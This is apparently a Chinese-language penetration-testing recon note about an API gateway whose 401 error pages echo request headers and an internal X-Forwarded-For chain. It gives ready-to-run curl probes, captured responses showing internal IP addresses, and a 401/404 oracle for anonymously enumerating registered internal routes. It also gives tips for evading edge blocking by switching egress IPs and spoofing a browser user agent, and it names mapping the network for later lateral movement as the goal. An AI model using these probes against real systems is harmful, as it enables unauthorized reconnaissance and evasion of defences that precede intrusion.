# API 网关 401 错误页回显请求头 + 内部 X-Forwarded-For 链

## 结论

API 网关（F5 BIG-IP + Oracle API Gateway，路径前缀 `/<APP>/interno/`）对「已注册但未携带 client 凭据」的路由返回 401，**并把调用方请求头与内部转发链回显进响应头**。匿名零凭据可重复触发，泄露目标内网 RFC1918 网段与外层网关拓扑。

## 1. 单发验证

```bash
curl -sk --noproxy '*' --http1.1 -D - -o /dev/null \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  -H 'Accept-Language: pt-BR' \
  'https://<GATEWAY_HOST>/<APP>/interno/permissao/v2/autorizacao/usuarios/permissoes?nomeFormulario=MDIPAASAD'
```

实测响应（节选）：

```
HTTP/1.1 401 Unauthorized
Accept-Language: pt-BR
Cf-Ipcountry: US
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Chrome/131.0.0.0 ...
X-Client-Certificate:
X-Forwarded-For: 200.122.218.34, 192.168.105.16, 10.210.95.4
X-Global-Transaction-Id: c4f0c2826af83a2902587212
X-Tls-Cipher: ECDHE-RSA-AES128-GCM-SHA256
X-Tls-Version: TLSv1.2
Content-Type: text/html
Content-Length: 411

<h1>401 - Unauthorized!</h1><p>Invalid client id or secret.</p>
```

要点：
- `X-Forwarded-For` 最左为客户端真实出口，其后的 `192.168.105.16`、`10.210.95.4` 是目标内网地址；
- `X-Tls-Version` / `X-Tls-Cipher` / `X-Client-Certificate` 说明前面还挂了 TLS 终结层与（未启用的）mTLS 层；
- `Accept-Language` / `User-Agent` / `Cf-Ipcountry` 是**你发出去的头被原样反射**，可作为「回显确实发生」的自证；
- 报错文案 `Invalid client id or secret.` 是网关自身的鉴权壳，业务逻辑尚未执行（fail-closed）。

## 2. 多条路由采样 → 拿到完整内网坐标

```bash
curl -sk --noproxy '*' --http1.1 -D - -o /dev/null \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  -H 'Accept-Language: pt-BR' \
  'https://<GATEWAY_HOST>/<APP>/interno/gcc/v2/instituicoes/<COOP>/colaboradores/<CPF>/perfis?ativo=1'
```

```
HTTP/1.1 401 Unauthorized
X-Forwarded-For: 200.122.218.34, 192.168.105.18, 10.210.95.7
Content-Length: 411

<h1>401 - Unauthorized!</h1><p>Invalid client id or secret.</p>
```

不同路由落在不同内部节点（192.168.105.16/18 ∈ 同一 /24，10.210.95.4/7 ∈ 另一段），多打几条即可刻画出内网分段与网关层数，为后续横向/绕过定位提供坐标。

## 3. 阴性对照：401/404 构成路由存在性 oracle

```bash
curl -sk --noproxy '*' --http1.1 -D - -o /dev/null \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  'https://<GATEWAY_HOST>/<APP>/interno/prt30/v1/configuracoes'
```

```
HTTP/1.1 404 Not Found
X-Global-Transaction-Id: 3e2dc7eb6af83a1a01bd85b1
Content-Length: 409

<h1>404 - Not Found!</h1><p>No resources match requested URI</p>
```

判据表：

| 现象 | 含义 |
|---|---|
| 401 / ~411B / `Invalid client id or secret.` / 有 XFF 回显 | 路由**已注册**，缺 client 凭据 |
| 404 / ~409B / `No resources match requested URI` / 无 XFF | 路由**未注册** |

通过这个差分可以匿名枚举网关对外注册了哪些内部路由（只有路径存在性，不含业务响应）。

## 4. 局限与止损

- 401 发生在业务逻辑之前，**拿不到任何业务数据/PII**；不要把它包装成「未授权访问 API」；
- 价值在于内网坐标与路由地图，属 low 级信息泄露；
- 不要对 `perfis`/`colaboradores` 这类含个人标识的路径做批量遍历——它们 fail-closed，批量只增加噪音与告警风险。

## 5. 常见失败原因

| 现象 | 原因 |
|---|---|
| 403 / CF 挑战页 / curl 000 | 出口 IP 被边缘拦，换出口并补完整浏览器 UA |
| 200 + 假 HTML | 忘了 `--noproxy '*'`，打到本机代理页 |
| 401 但响应头无 XFF | 该网关/策略版本未开请求头回显，与本条无关 |
| 统一 404/409B | 路径确实未注册，换路由再试 |

## 6. 已注册路由样例（仅路径存在性，均已 401 fail-closed）

- `/<APP>/interno/permissao/v2/autorizacao/usuarios/permissoes`
- `/<APP>/interno/gcc/v2/instituicoes/{coop}/colaboradores/{cpf}/perfis`
- 未注册对照：`/<APP>/interno/prt30/v1/configuracoes`